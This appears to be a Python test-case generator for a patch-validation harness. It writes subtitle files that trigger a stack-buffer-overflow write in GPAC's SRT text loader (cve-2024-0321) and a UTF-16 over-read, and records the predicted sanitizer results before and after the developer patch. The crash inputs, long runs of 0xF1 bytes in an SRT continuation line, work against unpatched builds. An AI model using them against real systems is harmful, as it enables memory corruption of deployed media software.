#!/usr/bin/env python3
"""Generate text-subtitle input files that probe the gf_text_get_utf8_line
destination-buffer invariant of gpac.cve-2024-0321.

Usage: python3 txtutf8_make_cases.py OUTDIR

The reported failure is a stack-buffer-overflow WRITE in
src/filters/load_text.c:gf_text_get_utf8_line at the strcpy that copies the
converted line szLineConv (bounded only by its own 2048-byte size) into the
caller buffer szLine of lineSize bytes.  The only caller that passes
lineSize < 2048 is the SRT continuation read txtin_process_srt
(load_text.c:996 at the base commit): gf_text_get_utf8_line(szLine+nb_empty,
2048-nb_empty, ...).  For unicode_type==0 (win-CP) each high-bit byte whose
successor is not a UTF-8 continuation byte expands 1 input byte to 2 output
bytes, so a continuation line longer than ~(lineSize-1)/2 such bytes makes
the converted line exceed lineSize and the strcpy overflow szLine.

The invariant probed: gf_text_get_utf8_line writes at most lineSize bytes
(terminator included) to szLine.  The developer patch clamps j to lineSize-1
before the unicode_type<=1 strcpy.

Each file is written with its case name as the stem and an .srt / .vtt /
.sub extension.  OUTDIR/expected.tsv records, per case, the predicted result
class on the base build and on the developer-patch build, a mechanism tag
(see below), the file name and a description.  The result classes are OK (no
sanitizer report), ASAN (a sanitizer report) and WRONG (a valid input that
fails to process); they are memory-safety oracles (see the note).

mech tags, used by scripts/txtutf8_predictions.py to derive the
instrumented-build predictions:
  u8_overflow : win-CP (unicode_type==0) converted line exceeds lineSize at
                the gf_text_get_utf8_line strcpy (load_text.c:381); the
                assertion marker fires on the base build.
  u16_probe   : UTF-16 input over-reads gf_text_guess_format szUTF[1024]
                (load_text.c:260) before the strcpy; a residual, ASAN on both
                builds, the gf_text_get_utf8_line marker never fires.
  none        : no overflow of the invariant.
"""
import os
import sys

# A win-CP byte that expands 1->2 in the unicode_type==0 branch: high bit set
# and, with an identical successor, (succ & 0xc0) != 0x80 so the first
# ("non UTF8 likely win-CP") sub-branch runs and emits a lead byte plus the
# masked byte.  0xF1 is the byte the dataset PoC uses.
EXP = b"\xf1"

VALID_CUE = b"1\n00:00:01,000 --> 00:00:02,000\nhello\n"


def srt_continuation(payload, n_empty=1, prefix=VALID_CUE):
    """A well-formed SRT cue, then n_empty blank lines, then payload as the
    next line.  The blank line with state!=0 enters the continuation loop and
    the payload is read through the lineSize<2048 call."""
    return prefix + b"\n" * n_empty + payload + b"\n"


def srt_text_line(payload):
    """payload as the text line of a cue, read through the full-2048 call
    (line 981), where lineSize==2048 and the converted line cannot exceed the
    destination; used as a boundary case."""
    return b"1\n00:00:01,000 --> 00:00:02,000\n" + payload + b"\n\n"


def u16le(s):
    return b"\xff\xfe" + s.encode("utf-16-le")


CASES = []


def add(name, data, before, after, mech, desc):
    CASES.append((name, data, before, after, mech, desc))


# --- reported failure and its neighbours (unicode_type==0, SRT continuation)
add("c0_cont_long", srt_continuation(EXP * 1500), "ASAN", "OK", "u8_overflow",
    "win-CP continuation line, 1500 expanding bytes -> converted >lineSize")
add("c0_cont_boundary_hi", srt_continuation(EXP * 1024), "ASAN", "OK", "u8_overflow",
    "win-CP continuation, 1024 expanding bytes -> converted 2047 >= lineSize 2047")
add("c0_cont_boundary_lo", srt_continuation(EXP * 1022), "OK", "OK", "none",
    "win-CP continuation, 1022 expanding bytes -> converted 2044 < lineSize 2047")
add("c0_cont_short", srt_continuation(EXP * 200), "OK", "OK", "none",
    "win-CP continuation, 200 expanding bytes -> short, no overflow")
add("c0_cont_2empty", srt_continuation(EXP * 1500, n_empty=3), "ASAN", "OK", "u8_overflow",
    "win-CP continuation after 3 blank lines -> nb_empty grows, smaller lineSize")

# --- direct (full-2048) long line must NOT overflow: boundary for lineSize
add("c0_text_long", srt_text_line(EXP * 1500), "OK", "OK", "none",
    "win-CP long line as cue text, read at full lineSize 2048 -> fits, no overflow")

# --- other txtin consumers whose callers never pass lineSize<2048
add("vtt_cont_long",
    b"WEBVTT\n\n00:00:01.000 --> 00:00:02.000\nhello\n\n" + EXP * 1500 + b"\n",
    "OK", "OK", "none",
    "WebVTT long win-CP line; the vtt parser calls with lineSize 2048 only")
add("sub_long",
    b"{1}{25}" + EXP * 1500 + b"\n", "OK", "OK", "none",
    "MicroDVD .sub long win-CP line; caller passes lineSize 2048 only")

# --- UTF-16 residual over-reads (different faulty state / function), present
#     on both builds; reached by UTF-16 input which the reported failure is not
add("u16_long",
    u16le("1\n00:00:01,000 --> 00:00:02,000\nhello\n\n" + "ಠ" * 1500 + "\n"),
    "ASAN", "ASAN", "u16_probe",
    "long UTF-16 file -> over-read in gf_text_guess_format szUTF[1024] probe (residual)")
add("u16_small",
    u16le("1\n00:00:01,000 --> 00:00:02,000\nhéllo\n\n"),
    "OK", "OK", "none",
    "short valid UTF-16 SRT -> processed, no over-read")

# --- plain valid baselines
add("valid_srt",
    b"1\n00:00:01,000 --> 00:00:02,000\nhello world\n\n", "OK", "OK", "none",
    "well-formed ASCII SRT, one cue")
add("valid_srt_accents",
    b"1\n00:00:01,000 --> 00:00:02,000\ncaf\xe9 na\xefve\n\n", "OK", "OK", "none",
    "well-formed SRT with a few win-CP bytes, no overflow")


EXT = {"vtt_cont_long": "vtt", "sub_long": "sub"}


def main():
    outdir = sys.argv[1]
    os.makedirs(outdir, exist_ok=True)
    rows = ["case\tbefore\tafter\tmech\tfile\tdesc"]
    for name, data, before, after, mech, desc in CASES:
        ext = EXT.get(name, "srt")
        fn = f"{name}.{ext}"
        with open(os.path.join(outdir, fn), "wb") as f:
            f.write(data)
        rows.append(f"{name}\t{before}\t{after}\t{mech}\t{fn}\t{desc}")
    with open(os.path.join(outdir, "expected.tsv"), "w") as f:
        f.write("\n".join(rows) + "\n")
    print(f"wrote {len(CASES)} cases to {outdir}")
    for r in rows[1:]:
        print(r)


if __name__ == "__main__":
    main()
